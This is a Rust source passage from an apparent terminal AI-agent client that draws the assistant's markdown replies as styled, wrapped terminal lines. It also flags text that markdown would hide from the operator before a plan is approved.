// SPDX-License-Identifier: Apache-2.0
// Copyright (c) Viacheslav Shynkarenko

//! The assistant's replies, drawn from the markdown they are written in.
//!
//! A reply is CommonMark with GitHub's tables, strikethrough and task lists,
//! and shown raw it reads as asterisks, backticks and pipes. It is parsed here
//! and drawn as styled lines: emphasis as bold and italic, code in a colour of
//! its own, lists with hanging indents, code blocks behind a gutter —
//! highlighted where the fence names a language [`crate::syntax`] reads — and
//! tables with their columns lined up.
//!
//! Wrapping is done here, word by word across the styled runs, rather than by
//! the widget. The transcript scrolls by wrapped lines, so it has to know how
//! many a reply takes before it is drawn — the same reason [`crate::text`]
//! wraps plain text up front.
//!
//! A reply still streaming is parsed as it stands. An emphasis or a code span
//! not closed yet reads as the characters typed so far, and becomes styled
//! when its closing mark arrives.

use std::borrow::Cow;

use pulldown_cmark::{Alignment, CodeBlockKind, Event, HeadingLevel, Options, Parser, Tag, TagEnd};
use ratatui::style::{Modifier, Style};
use ratatui::text::{Line, Span};

use crate::syntax::{Highlighter, Language, paint};
use crate::text;
use crate::theme::Theme;

/// What stands before an image's alt text where the image cannot be drawn.
///
/// One cell wide in every terminal: a picture emoji is drawn two cells wide
/// by some terminals and measured as one, which pushed the rest of its row out
/// of line with the cells the shell counted for it.
const IMAGE_MARK: &str = "\u{29c9} ";

/// A piece of text in one style, and how the whitespace in it is drawn.
type Run = (String, Style, Spacing);

/// How a run's whitespace is drawn between its words.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Spacing {
    /// A run of it is one space, as prose reads: where the source broke a
    /// line or put two spaces is not part of what it says.
    Collapsed,
    /// Every space as written, as inside a code span: `sed 's/  / /'` says
    /// what it does with how many spaces it holds.
    Kept,
}

/// What a table cell holds: its runs.
type Cell = Vec<Run>;

/// The runs of the block being drawn, how many bytes of text they hold, and
/// where among those bytes the image marks lie.
///
/// The length is kept as runs are added rather than summed when asked: it
/// is asked as every link and image opens, and a paragraph of thousands of
/// links would sum every run before each one. The marks are kept as they are
/// added for the same reason: a link's own words start past the marks of the
/// images it opens with, and images nested thousands deep would read back
/// through every mark before each one closed.
#[derive(Debug, Default)]
struct Gathered {
    runs: Vec<Run>,
    len: usize,
    /// Each stretch of image marks added one straight after another, as the
    /// byte range it takes, in the order they were added.
    marks: Vec<(usize, usize)>,
}

impl Gathered {
    /// Adds `text` in `style`, to the last run where it is drawn alike.
    fn push(&mut self, text: &str, style: Style, spacing: Spacing) {
        self.len = self.len.saturating_add(text.len());
        match self.runs.last_mut() {
            Some((last, last_style, last_spacing))
                if *last_style == style && *last_spacing == spacing =>
            {
                last.push_str(text);
            }
            _ => self.runs.push((text.to_owned(), style, spacing)),
        }
    }

    /// The runs gathered, leaving none.
    fn take(&mut self) -> Vec<Run> {
        self.len = 0;
        self.marks.clear();
        std::mem::take(&mut self.runs)
    }

    /// Adds an image's mark in `style`.
    fn push_mark(&mut self, style: Style) {
        let start = self.len;
        self.push(IMAGE_MARK, style, Spacing::Collapsed);
        match self.marks.last_mut() {
            Some((_, end)) if *end == start => *end = self.len,
            _ => self.marks.push((start, self.len)),
        }
    }

    /// Whether the text gathered after the first `at` bytes, past the image
    /// marks it opens with, is `text`. Costs what `text` is, however much was
    /// gathered after `at`.
    fn says_past_marks(&self, at: usize, text: &str) -> bool {
        let stretch = self.marks.partition_point(|(_, end)| *end <= at);
        let words = match self.marks.get(stretch) {
            Some((start, end)) if *start <= at => *end,
            _ => at,
        };
        self.len.checked_sub(words) == Some(text.len())
            && self.since(words).as_deref() == Some(text)
    }

    /// The text gathered after the first `at` bytes, read from the last run
    /// back so that it costs what that text is, not what came before it.
    /// `None` where `at` is past the text or inside a character.
    fn since(&self, at: usize) -> Option<String> {
        let mut left = self.len.checked_sub(at)?;
        let mut pieces = Vec::new();
        for (text, _, _) in self.runs.iter().rev() {
            if left == 0 {
                break;
            }
            let start = text.len().saturating_sub(left);
            pieces.push(text.get(start..)?);
            left = left.saturating_sub(text.len());
        }
        Some(pieces.into_iter().rev().collect())
    }
}

/// The gutter a code block's lines sit behind.
const CODE_GUTTER: &str = "│ ";

/// The gutter of a code block's row that goes on with the line above it,
/// cut there only because the pane had no more room: so the operator sees a
/// command drawn over three rows is one line, and a copy joins the rows back
/// into it.
const CODE_CUT: &str = "┆ ";

/// Before a fenced code block's label, on its first row.
const LABEL_MARK: &str = "╭ ";

/// Under [`LABEL_MARK`], before the rows a long label wraps to.
const LABEL_UNDER: &str = "  ";

/// What a block quote's lines sit behind.
const QUOTE_BAR: &str = "▎ ";

/// Whether `c` is a mark a block draws in front of every one of its lines —
/// a quote's bar, a code block's gutter — rather than only its first, as a
/// bullet is: a line that has one where the line above has it goes on with
/// the block's text, however the pane wrapped it.
pub(crate) fn is_carried_mark(c: char) -> bool {
    [QUOTE_BAR, CODE_GUTTER, CODE_CUT]
        .iter()
        .any(|mark| mark.starts_with(c))
}

/// Whether `c` is the mark of a code row cut for room, [`CODE_CUT`].
pub(crate) fn is_code_cut(c: char) -> bool {
    CODE_CUT.starts_with(c)
}

/// Whether a row whose mark in a column is `below` goes on with the block of
/// the row above, whose mark in that column is `above`: the same mark, or a
/// code row cut for room under any row of its block.
pub(crate) fn carries_on(above: char, below: char) -> bool {
    let code = |c: char| CODE_GUTTER.starts_with(c) || CODE_CUT.starts_with(c);
    (above == below && is_carried_mark(below)) || (is_code_cut(below) && code(above))
}

/// Where a row of a code block drawn among `spans` in `theme` has its
/// gutter: the index of the span that draws it, and whether the row goes on
/// with the line above, cut for room. `None` for any other row.
///
/// A code row is drawn as the marks of the blocks around it, then the
/// gutter, then its code — one span, or one for each token of a highlighted
/// line — so the gutter is the first span that is not a mark or a blank:
/// drawn as nothing but the gutter, in the style the gutter is drawn in.
/// Words of a reply that happen to read `│ ` are drawn in the style of
/// words. Asked of every row a copy reads, so it looks no further than the
/// first span that is neither.
pub(crate) fn code_gutter(spans: &[Span<'_>], theme: &Theme) -> Option<(usize, bool)> {
    for (at, span) in spans.iter().enumerate() {
        let cut = match span.content.as_ref() {
            CODE_GUTTER => false,
            CODE_CUT => true,
            content
                if content
                    .chars()
                    .all(|c| c.is_whitespace() || is_carried_mark(c)) =>
            {
                continue;
            }
            _ => return None,
        };
        return (span.style == gutter_style(theme) && at + 1 < spans.len()).then_some((at, cut));
    }
    None
}

/// The style a code block's gutter is drawn in.
fn gutter_style(theme: &Theme) -> Style {
    Style::new().fg(theme.dim)
}

/// Between two table columns.
const COLUMN_GAP: &str = " │ ";

/// The markdown a reply is read as: CommonMark with GitHub's extensions.
fn options() -> Options {
    let mut options = Options::empty();
    options.insert(Options::ENABLE_TABLES);
    options.insert(Options::ENABLE_STRIKETHROUGH);
    options.insert(Options::ENABLE_TASKLISTS);
    options.insert(Options::ENABLE_FOOTNOTES);
    options
}

/// Draws `source` as lines no wider than `width` cells.
pub fn render(source: &str, width: usize, theme: &Theme) -> Vec<Line<'static>> {
    let mut renderer = Renderer::new(width.max(1), theme);
    for event in Parser::new_ext(source, options()) {
        renderer.event(event);
    }
    renderer.finish()
}

/// Draws `source` as [`render`] does, but with its lines broken and spaced
/// as written: each line of a paragraph its own row, its indentation and
/// every space in it kept and a tab out to its stop, as the CLI draws an
/// answer's preview — a sketch or a snippet laid out by hand, which read as
/// one paragraph lost the layout it was drawn to show.
///
/// Indentation is kept outside lists and quotes only, where the source's
/// leading whitespace is the line's own rather than the block's. A tab
/// inside a line is put out to a stop counted from where the run of text it
/// is in starts.
pub fn render_as_written(source: &str, width: usize, theme: &Theme) -> Vec<Line<'static>> {
    let mut renderer = Renderer::new(width.max(1), theme);
    renderer.as_written = true;
    let mut line_from = None;
    for (event, range) in Parser::new_ext(source, options()).into_offset_iter() {
        if let Some(from) = line_from.take() {
            let written = source.get(from..range.start).unwrap_or_default();
            if written.chars().all(|c| c == ' ' || c == '\t') {
                renderer.lead(written);
            }
        }
        line_from = match &event {
            Event::SoftBreak | Event::HardBreak => Some(range.end),
            Event::Start(Tag::Paragraph) => source
                .get(..range.start)
                .map(|before| before.rfind('\n').map_or(0, |at| at + 1)),
            _ => None,
        };
        renderer.event(event);
    }
    renderer.finish()
}

/// The room [`unbroken`] draws in: more than any line of a reply takes, yet
/// far enough below `usize::MAX` that adding an indent to it cannot overflow.
const UNBROKEN: usize = usize::MAX / 4;

/// `source`'s words as [`render`] draws them, a line to each line the source
/// breaks and none broken for want of room: an escaped `\_` as the `_` drawn,
/// `&amp;` as `&`, a link's destination after its text.
///
/// For telling a word the pane cut at the end of a row from two words, by the
/// text the rows were drawn from: the source as written holds a link with an
/// escape in it otherwise than it is drawn, so it read as holding the part
/// before the cut and never the two parts together, and a click opened the
/// part before the cut.
pub(crate) fn unbroken(source: &str) -> Vec<String> {
    // The text is all that is read of what this renders, so no theme need be
    // looked up for each reply a copy or an export reads.
    let mut renderer = Renderer::new(UNBROKEN, &crate::theme::BLANK);
    renderer.unbroken = true;
    for event in Parser::new_ext(source, options()) {
        renderer.event(event);
    }
    renderer
        .finish()
        .iter()
        .map(|line| {
            line.spans
                .iter()
                .map(|span| span.content.as_ref())
                .collect()
        })
        .collect()
}

/// The words of the heading `source` opens with, as [`render`] draws them on
/// one line, and the byte where what follows the heading starts — or `None`
/// where `source` opens with anything else, or with a heading of no words.
///
/// For a plan, whose opening heading is what its question is titled by.
pub(crate) fn opening_heading(source: &str) -> Option<(String, usize)> {
    let mut events = Parser::new_ext(source, options()).into_offset_iter();
    let (Event::Start(Tag::Heading { .. }), range) = events.next()? else {
        return None;
    };
    let words = unbroken(source.get(range.clone())?).join(" ");
    let words = words.trim();
    (!words.is_empty()).then(|| (words.to_owned(), range.end))
}

/// Whether [`render`] would leave some of `source`'s words undrawn, as
/// markdown means it to: a link reference definition, which only lends its
/// destination and title to the links that name it, a link's or an image's
/// title, which [`render`] draws nowhere, and a table cell past the number
/// its header has, which GitHub's tables ignore.
///
/// For text the operator approves as written, such as a plan: a line that
/// draws nothing is still a line the agent reads and carries out.
pub(crate) fn hides_text(source: &str) -> bool {
    let parser = Parser::new_ext(source, options()).into_offset_iter();
    // Every definition, the second of two with one label too, leaves its
    // label among them: the first is kept and the rest are not drawn either.
    if parser.reference_definitions().iter().next().is_some() {
        return true;
    }
    let mut cells_end = None;
    for (event, range) in parser {
        // What a character reference decodes to is drawn, not the reference:
        // a tag, a selector or a zero-width character written as one draws
        // as nothing, as it would written out, which the source alone does
        // not show.
        let decoded = match &event {
            Event::Text(text) | Event::Code(text) => Some(text.as_ref()),
            Event::Start(Tag::CodeBlock(CodeBlockKind::Fenced(info))) => Some(info.as_ref()),
            Event::Start(Tag::Link { dest_url, .. } | Tag::Image { dest_url, .. }) => {
                Some(dest_url.as_ref())
            }
            _ => None,
        };
        if decoded.is_some_and(|text| {
            matches!(
                crate::text::controls_shown_in_rows(text),
                std::borrow::Cow::Owned(_)
            )
        }) {
            return true;
        }
        match event {
            // A title is drawn nowhere: a terminal has no tooltip to lend it.
            Event::Start(Tag::Link { title, .. } | Tag::Image { title, .. })
                if !title.trim().is_empty() =>
            {
                return true;
            }
            Event::Start(Tag::TableRow | Tag::TableHead) => cells_end = Some(range.start),
            Event::End(TagEnd::TableCell) => cells_end = Some(range.end),
            Event::End(TagEnd::TableRow | TagEnd::TableHead) => {
                let past_cells = cells_end
                    .and_then(|end| source.get(end..range.end))
                    .unwrap_or_default();
                if past_cells.chars().any(|c| !c.is_whitespace() && c != '|') {
                    return true;
                }
                cells_end = None;
            }
            _ => {}
        }
    }
    false
}

/// What an enclosing block puts in front of the lines inside it: a bullet or a
/// number on the first line, spaces under it on the rest, or a quote's bar on
/// every one.
#[derive(Debug)]
struct Indent {
    first: String,
    rest: String,
    style: Style,
    /// The cells `rest` takes, which is what `first` takes too, worked out
    /// once: the room is asked for on every block opened and closed.
    cells: usize,
    /// Whether the first line has been drawn, after which every line takes
    /// `rest`.
    used: bool,
}

impl Indent {
    fn new(first: String, rest: String, style: Style) -> Self {
        let cells = text::width(&rest);
        Self {
            first,
            rest,
            style,
            cells,
            used: false,
        }
    }
}

/// A table being read: its column alignments, its rows so far, and the cell
/// being filled.
#[derive(Debug, Default)]
struct Table {
    alignments: Vec<Alignment>,
    header: Vec<Cell>,
    rows: Vec<Vec<Cell>>,
    row: Vec<Cell>,
    in_header: bool,
}

#[derive(Debug)]
struct Renderer<'t> {
    width: usize,
    theme: &'t Theme,
    lines: Vec<Line<'static>>,
    /// The paragraph, heading or list item text being gathered.
    runs: Gathered,
    /// The inline style in force, innermost last.
    styles: Vec<Style>,
    indents: Vec<Indent>,
    /// How many of `indents` are list items', counted as they open and close
    /// so that a block opened deep inside quotes does not look through every
    /// one of them to learn whether it is in an item.
    items: usize,
    /// The next number of each open list, `None` for a bulleted one.
    lists: Vec<Option<u64>>,
    /// A fenced or indented code block being gathered.
    code: Option<String>,
    /// The language the code block being gathered is highlighted in: the
    /// one its fence's label names, where the highlighter reads it.
    code_language: Option<Language>,
    table: Option<Table>,
    /// For each link or image open, where it leads and how much text had
    /// been gathered when it opened, so its own text can be told apart.
    destinations: Vec<(String, usize)>,
    /// Whether the room is [`UNBROKEN`]'s, where a rule is drawn short: as
    /// wide as the room, each would be gigabytes.
    unbroken: bool,
    /// Whether lines break and space as the source writes them
    /// ([`render_as_written`]).
    as_written: bool,
    /// The spaces the line being gathered was indented with, drawn before
    /// each row it wraps to; empty but where it is drawn as written.
    lead: String,
}

impl<'t> Renderer<'t> {
    fn new(width: usize, theme: &'t Theme) -> Self {
        Self {
            width,
            theme,
            lines: Vec::new(),
            runs: Gathered::default(),
            styles: vec![Style::new().fg(theme.fg)],
            indents: Vec::new(),
            items: 0,
            lists: Vec::new(),
            code: None,
            code_language: None,
            table: None,
            destinations: Vec::new(),
            unbroken: false,
            as_written: false,
            lead: String::new(),
        }
    }

    fn style(&self) -> Style {
        self.styles.last().copied().unwrap_or_default()
    }

    fn push_style(&mut self, change: impl FnOnce(Style) -> Style) {
        let next = change(self.style());
        self.styles.push(next);
    }

    fn pop_style(&mut self) {
        if self.styles.len() > 1 {
            self.styles.pop();
        }
    }

    fn event(&mut self, event: Event<'_>) {
        match event {
            Event::Start(tag) => self.start(tag),
            Event::End(tag) => self.end(tag),
            Event::Text(text) => match &mut self.code {
                Some(code) => code.push_str(&text),
                None => self.text(&text, self.style()),
            },
            Event::Code(code) => {
                let style = self.style().fg(self.theme.code);
                self.run(&text::expand_tabs(&code), style, Spacing::Kept);
            }
            Event::SoftBreak if self.as_written => self.flush(),
            Event::SoftBreak => self.text(" ", self.style()),
            Event::HardBreak => self.flush(),
            Event::Rule => {
                self.flush();
                self.gap();
                let cells = match self.unbroken {
                    true => 1,
                    false => self.room(),
                };
                let rule = "─".repeat(cells);
                let style = Style::new().fg(self.theme.dim);
                self.emit(vec![Span::styled(rule, style)]);
            }
            Event::TaskListMarker(done) => {
                let marker = if done { "☑ " } else { "☐ " };
                self.text(marker, self.style());
            }
            // Markup the shell has no way to draw is shown as it was written,
            // which is what the operator would read in the raw reply anyway.
            Event::Html(html) | Event::InlineHtml(html) => self.text(&html, self.style()),
            Event::InlineMath(math) | Event::DisplayMath(math) => {
                self.text(&math, self.style().fg(self.theme.code));
            }
            Event::FootnoteReference(name) => self.text(&format!("[^{name}]"), self.style()),
        }
    }

    fn start(&mut self, tag: Tag<'_>) {
        match tag {
            Tag::Paragraph => self.gap(),
            Tag::Heading { level, .. } => self.start_heading(level),
            Tag::BlockQuote(_) => self.start_block_quote(),
            Tag::CodeBlock(kind) => self.start_code_block(kind),
            // No blank line before a list: it most often follows the sentence
            // that introduces it (`It does three things:`), and reads as part
            // of it. A list inside an item ends the item's own text first.
            Tag::List(start) => {
                self.flush();
                self.lists.push(start);
            }
            Tag::Item => self.start_item(),
            Tag::Table(alignments) => self.start_table(alignments),
            Tag::TableHead => {
                if let Some(table) = &mut self.table {
                    table.in_header = true;
                }
                self.push_style(|style| style.add_modifier(Modifier::BOLD));
            }
            Tag::TableRow | Tag::TableCell => {}
            Tag::Emphasis => self.push_style(|style| style.add_modifier(Modifier::ITALIC)),
            Tag::Strong => self.push_style(|style| style.add_modifier(Modifier::BOLD)),
            Tag::Strikethrough => {
                self.push_style(|style| style.add_modifier(Modifier::CROSSED_OUT));
            }
            Tag::Link { dest_url, .. } => {
                self.open_destination(&dest_url);
                let link = self.theme.agent;
                self.push_style(|style| style.fg(link).add_modifier(Modifier::UNDERLINED));
            }
            // An image cannot be drawn; its alt text, which arrives as text
            // inside it, is what stands in for it.
            Tag::Image { dest_url, .. } => {
                self.runs.push_mark(self.style());
                self.open_destination(&dest_url);
            }
            // Drawn where it is written, which is the end of a reply as a
            // rule, marked with the name its reference in the text has. It
            // can open inside a tight list item too, so it ends the item's
            // text first, as the blocks below do.
            Tag::FootnoteDefinition(name) => {
                self.flush();
                self.gap();
                let dim = self.theme.dim;
                self.text(&format!("[^{name}] "), Style::new().fg(dim));
            }
            // A tight list item's own text arrives with no paragraph around
            // it, so every block that can open inside an item — this one, a
            // quote, a heading, a rule, a list — ends that text first, or the
            // text would be drawn after the block or run into its first word.
            Tag::HtmlBlock => self.flush(),
            Tag::DefinitionList
            | Tag::DefinitionListTitle
            | Tag::DefinitionListDefinition
            | Tag::MetadataBlock(_)
            | Tag::Superscript
            | Tag::Subscript => {}
        }
    }

    fn start_heading(&mut self, level: HeadingLevel) {
        self.flush();
        self.gap();
        let underline = level == HeadingLevel::H1;
        let title = self.theme.title;
        self.push_style(|style| {
            let style = style.fg(title).add_modifier(Modifier::BOLD);
            match underline {
                true => style.add_modifier(Modifier::UNDERLINED),
                false => style,
            }
        });
    }

    fn start_block_quote(&mut self) {
        self.flush();
        self.gap();
        self.indents.push(Indent::new(
            QUOTE_BAR.to_owned(),
            QUOTE_BAR.to_owned(),
            Style::new().fg(self.theme.dim),
        ));
        let dim = self.theme.dim;
        self.push_style(|style| style.fg(dim).add_modifier(Modifier::ITALIC));
    }

    fn start_code_block(&mut self, kind: CodeBlockKind<'_>) {
        self.flush();
        self.gap();
        self.code_language = None;
        if let CodeBlockKind::Fenced(label) = kind
            && !label.is_empty()
        {
            self.code_label(&label);
            self.code_language = Language::from_label(&label);
        }
        self.code = Some(String::new());
    }

    /// A fence's info string above its code, whole: wrapped under itself
    /// rather than cut at the edge, since past its first word it is words
    /// the agent wrote — and in a plan, words the agent carries out.
    fn code_label(&mut self, label: &str) {
        let room = self.room().saturating_sub(text::width(LABEL_MARK)).max(1);
        let style = Style::new().fg(self.theme.dim);
        for (at, row) in text::wrap_keeping_spaces(label, room)
            .into_iter()
            .enumerate()
        {
            let lead = match at {
                0 => LABEL_MARK,
                _ => LABEL_UNDER,
            };
            self.emit(vec![Span::styled(format!("{lead}{row}"), style)]);
        }
    }

    fn start_item(&mut self) {
        self.flush();
        let marker = match self.lists.last_mut() {
            Some(Some(number)) => {
                let marker = format!("{number}. ");
                *number += 1;
                marker
            }
            _ => "• ".to_owned(),
        };
        let rest = " ".repeat(text::width(&marker));
        self.indents
            .push(Indent::new(marker, rest, Style::new().fg(self.theme.hot)));
        self.items = self.items.saturating_add(1);
    }

    fn start_table(&mut self, alignments: Vec<Alignment>) {
        self.flush();
        self.gap();
        self.table = Some(Table {
            alignments,
            ..Table::default()
        });
    }

    fn end(&mut self, tag: TagEnd) {
        match tag {
            TagEnd::Paragraph | TagEnd::HtmlBlock => self.flush(),
            TagEnd::Heading(_) => {
                self.flush();
                self.pop_style();
            }
            TagEnd::BlockQuote(_) => {
                self.flush();
                self.indents.pop();
                self.pop_style();
            }
            TagEnd::CodeBlock => {
                let code = self.code.take().unwrap_or_default();
                self.code_lines(&code);
            }
            TagEnd::List(_) => {
                self.lists.pop();
            }
            TagEnd::Item => {
                self.flush();
                self.indents.pop();
                self.items = self.items.saturating_sub(1);
            }
            TagEnd::TableCell => {
                let cell = self.runs.take();
                if let Some(table) = &mut self.table {
                    table.row.push(cell);
                }
            }
            TagEnd::TableHead => {
                if let Some(table) = &mut self.table {
                    table.header = std::mem::take(&mut table.row);
                    table.in_header = false;
                }
                self.pop_style();
            }
            TagEnd::TableRow => {
                if let Some(table) = &mut self.table {
                    let row = std::mem::take(&mut table.row);
                    table.rows.push(row);
                }
            }
            TagEnd::Table => {
                if let Some(table) = self.table.take() {
                    self.table_lines(&table);
                }
            }
            TagEnd::Emphasis | TagEnd::Strong | TagEnd::Strikethrough => self.pop_style(),
            TagEnd::Link => {
                self.pop_style();
                self.close_destination();
            }
            TagEnd::Image => self.close_destination(),
            TagEnd::FootnoteDefinition
            | TagEnd::DefinitionList
            | TagEnd::DefinitionListTitle
            | TagEnd::DefinitionListDefinition
            | TagEnd::MetadataBlock(_)
            | TagEnd::Superscript
            | TagEnd::Subscript => {}
        }
    }

    fn open_destination(&mut self, destination: &str) {
        let at = self.runs.len;
        self.destinations.push((destination.to_owned(), at));
    }

    /// Says where a link or an image leads, after its text, where that is not
    /// what its text already says: the text is the agent's words, and the
    /// address is where following it would go.
    fn close_destination(&mut self) {
        let Some((destination, at)) = self.destinations.pop() else {
            return;
        };
        if destination.is_empty() || self.runs.says_past_marks(at, &drawable(&destination)) {
            return;
        }
        let dim = self.theme.dim;
        self.text(&format!(" ({destination})"), Style::new().fg(dim));
    }

    fn text(&mut self, text: &str, style: Style) {
        match self.as_written {
            true => self.run(&text::expand_tabs(text), style, Spacing::Kept),
            false => self.run(text, style, Spacing::Collapsed),
        }
    }

    /// Indents the line about to be gathered by `written`, the whitespace
    /// the source opened it with — but inside a list or a quote, whose own
    /// indentation is part of that whitespace and is drawn as its marks.
    fn lead(&mut self, written: &str) {
        if !self.indents.is_empty() || self.code.is_some() || self.table.is_some() {
            return;
        }
        let mut lead = text::expand_tabs(written);
        // Spaces alone, so a byte is a cell; at most half the room, as an
        // enclosing block's indent is, so the text keeps a column to wrap in.
        lead.truncate(self.room() / 2);
        self.lead = lead;
    }

    fn run(&mut self, text: &str, style: Style, spacing: Spacing) {
        self.runs.push(&drawable(text), style, spacing);
    }

    /// Puts a blank line before a block, unless it opens the reply, follows a
    /// blank line already, or sits inside a list item, where blocks follow one
    /// another tightly the way the item's text does.
    fn gap(&mut self) {
        let in_item = self.items > 0;
        let after_blank = self.lines.last().is_none_or(|line| line.width() == 0);
        if !in_item && !after_blank {
            self.lines.push(Line::from(""));
        }
    }

    /// The columns left for text once the drawn indents are paid.
    fn room(&self) -> usize {
        let indent: usize = self.indents[self.outermost_drawn()..]
            .iter()
            .map(|i| i.cells)
            .sum();
        self.width.saturating_sub(indent).max(1)
    }

    /// The first of the enclosing blocks whose indent is drawn. Indents take
    /// at most half the width, the innermost first: past that, each level
    /// deeper would leave its text a narrower column, until a word a cell
    /// wide stood behind a line wider than the pane. The bullet or bar
    /// nearest the text is the one that says what the text is in.
    fn outermost_drawn(&self) -> usize {
        let limit = self.width / 2;
        let mut taken: usize = 0;
        for (at, indent) in self.indents.iter().enumerate().rev() {
            taken = taken.saturating_add(indent.cells);
            if taken > limit {
                return at + 1;
            }
        }
        0
    }

    /// Wraps the gathered runs and emits them.
    fn flush(&mut self) {
        let runs = self.runs.take();
        let lead = std::mem::take(&mut self.lead);
        let room = self.room().saturating_sub(lead.len()).max(1);
        for mut line in wrap_runs(&runs, room) {
            if !lead.is_empty() {
                line.insert(0, Span::raw(lead.clone()));
            }
            self.emit(line);
        }
    }

    /// Emits one line behind the enclosing blocks' drawn indents. An indent
    /// not drawn still counts as used, so the first line it would have
    /// marked is not marked again further down.
    ///
    /// Only the drawn indents and the unused ones are visited, so a line
    /// costs what its own marks cost however deep the blocks around it go.
    /// The unused ones are always the innermost: an indent is pushed unused
    /// on top of the others, every line marks them all, and only the
    /// innermost is ever popped.
    fn emit(&mut self, content: Vec<Span<'static>>) {
        let drawn = self.outermost_drawn();
        let marks = self.indents.get(drawn..).unwrap_or_default();
        let mut spans = Vec::with_capacity(marks.len() + content.len());
        for indent in marks {
            let marker = match indent.used {
                true => &indent.rest,
                false => &indent.first,
            };
            spans.push(Span::styled(marker.clone(), indent.style));
        }
        for indent in self.indents.iter_mut().rev() {
            if indent.used {
                break;
            }
            indent.used = true;
        }
        spans.extend(content);
        self.lines.push(Line::from(spans));
    }

    /// A code block's lines behind the gutter, as written: code is not
    /// rewrapped, because where its lines break is part of what it says. A line
    /// wider than the pane is cut into pieces, each after the first behind
    /// [`CODE_CUT`]. Tabs are expanded, since a cell cannot draw one. In a
    /// language the highlighter reads, each piece is coloured by what its
    /// tokens are, and what is none of them is drawn in the code colour.
    fn code_lines(&mut self, code: &str) {
        let room = self.room().saturating_sub(text::width(CODE_GUTTER)).max(1);
        let gutter = gutter_style(self.theme);
        let style = Style::new().fg(self.theme.code);
        let mut highlighter = self.code_language.map(Highlighter::new);
        for line in code.trim_end_matches('\n').split('\n') {
            let expanded = text::expand_tabs(line);
            let tokens = highlighter
                .as_mut()
                .map(|highlighter| highlighter.line(&expanded))
                .unwrap_or_default();
            if expanded.is_empty() {
                self.emit(vec![
                    Span::styled(CODE_GUTTER, gutter),
                    Span::styled("", style),
                ]);
                continue;
            }
            let mut from = 0;
            for (at, piece) in text::split_to_width(&expanded, room)
                .into_iter()
                .enumerate()
            {
                let mark = if at == 0 { CODE_GUTTER } else { CODE_CUT };
                let mut spans = vec![Span::styled(mark, gutter)];
                spans.extend(paint::spans(
                    &expanded, &tokens, from, piece, style, self.theme,
                ));
                from += piece.len();
                self.emit(spans);
            }
        }
    }

    /// A table with its columns lined up, the header in bold over a rule.
    ///
    /// Columns take the width their widest cell needs while the table fits.
    /// When it does not, the narrow columns keep theirs and the wide ones share
    /// what is left, wrapping their cells: a table cut at the edge would lose
    /// the columns a reader most often wants, the last ones. Where even that
    /// leaves a column too narrow to read, the table is drawn a row at a
    /// time instead, each cell on lines of its own after its column's header.
    fn table_lines(&mut self, table: &Table) {
        let columns = std::iter::once(&table.header)
            .chain(&table.rows)
            .map(Vec::len)
            .max()
            .unwrap_or(0);
        if columns == 0 {
            return;
        }
        let natural: Vec<usize> = (0..columns)
            .map(|column| {
                std::iter::once(&table.header)
                    .chain(&table.rows)
                    .filter_map(|row| row.get(column))
                    .map(|cell| cell.iter().map(|(text, _, _)| text::width(text)).sum())
                    .max()
                    .unwrap_or(0)
                    .max(1)
            })
            .collect();
        let gaps = text::width(COLUMN_GAP) * (columns - 1);
        let Some(widths) = fit_columns(&natural, self.room().saturating_sub(gaps)) else {
            self.stacked_table(table);
            return;
        };

        let separator = Style::new().fg(self.theme.dim);
        if !table.header.is_empty() {
            self.table_row(&table.header, &widths, &table.alignments);
            let rule: Vec<String> = widths.iter().map(|w| "─".repeat(*w)).collect();
            self.emit(vec![Span::styled(rule.join("─┼─"), separator)]);
        }
        for row in &table.rows {
            self.table_row(row, &widths, &table.alignments);
        }
    }

    /// A table a row at a time, each cell as `header: value` wrapped to the
    /// pane, the rows a blank line apart. A table still streaming that has
    /// no row yet shows its headers, one to a line.
    fn stacked_table(&mut self, table: &Table) {
        if table.rows.is_empty() {
            for cell in &table.header {
                for line in wrap_runs(cell, self.room()) {
                    self.emit(line);
                }
            }
            return;
        }
        let label = Style::new().fg(self.theme.dim);
        for (at, row) in table.rows.iter().enumerate() {
            if at > 0 {
                self.emit(Vec::new());
            }
            for (column, cell) in row.iter().enumerate() {
                let mut runs: Vec<Run> = table.header.get(column).cloned().unwrap_or_default();
                if !runs.is_empty() {
                    runs.push((": ".to_owned(), label, Spacing::Collapsed));
                }
                runs.extend(cell.iter().cloned());
                for line in wrap_runs(&runs, self.room()) {
                    self.emit(line);
                }
            }
        }
    }

    fn table_row(&mut self, row: &[Cell], widths: &[usize], alignments: &[Alignment]) {
        let wrapped: Vec<Vec<Vec<Span<'static>>>> = widths
            .iter()
            .enumerate()
            .map(|(column, width)| {
                wrap_runs(row.get(column).map_or(&[][..], Vec::as_slice), *width)
            })
            .collect();
        let height = wrapped.iter().map(Vec::len).max().unwrap_or(0).max(1);
        let separator = Style::new().fg(self.theme.dim);

        for at in 0..height {
            let mut spans = Vec::new();
            for (column, width) in widths.iter().enumerate() {
                if column > 0 {
                    spans.push(Span::styled(COLUMN_GAP, separator));
                }
                let cell = wrapped
                    .get(column)
                    .and_then(|lines| lines.get(at))
                    .cloned()
                    .unwrap_or_default();
                spans.extend(format_cell(cell, *width, alignments.get(column)));
            }
            // Trailing padding would only be spaces at the pane's edge.
            if let Some(last) = spans.last()
                && last.content.trim().is_empty()
            {
                spans.pop();
            }
            self.emit(spans);
        }
    }

    fn finish(mut self) -> Vec<Line<'static>> {
        self.flush();
        if let Some(code) = self.code.take() {
            // A code block still streaming: what has arrived is shown.
            self.code_lines(&code);
        }
        if let Some(table) = self.table.take() {
            self.table_lines(&table);
        }
        while self.lines.last().is_some_and(|line| line.width() == 0) {
            self.lines.pop();
        }
        self.lines
    }
}

/// `text` without its control characters, but for the whitespace ones, which
/// the wrap reads as the blank between two words.
///
/// Ratatui draws nothing for a control character, yet lays the span after it
/// out a cell further on for each one: it measures a span by its string's
/// width, where a control character counts a cell, and draws it a grapheme at
/// a time, where it counts none. So a reply holding an escape drew the styled
/// word after it to the right of where it was measured, cut the end of its
/// line at the pane's edge and put a table's columns out of line, and find
/// and a selection marked cells other than the ones drawn.
fn drawable(text: &str) -> Cow<'_, str> {
    let dropped = |c: char| c.is_control() && !c.is_whitespace();
    match text.contains(dropped) {
        true => Cow::Owned(text.chars().filter(|c| !dropped(*c)).collect()),
        false => Cow::Borrowed(text),
    }
}

/// Formats a single table cell's spans according to column width and alignment.
fn format_cell(
    cell: Vec<Span<'static>>,
    width: usize,
    alignment: Option<&Alignment>,
) -> Vec<Span<'static>> {
    let used: usize = cell.iter().map(|span| text::width(&span.content)).sum();
    let pad = " ".repeat(width.saturating_sub(used));
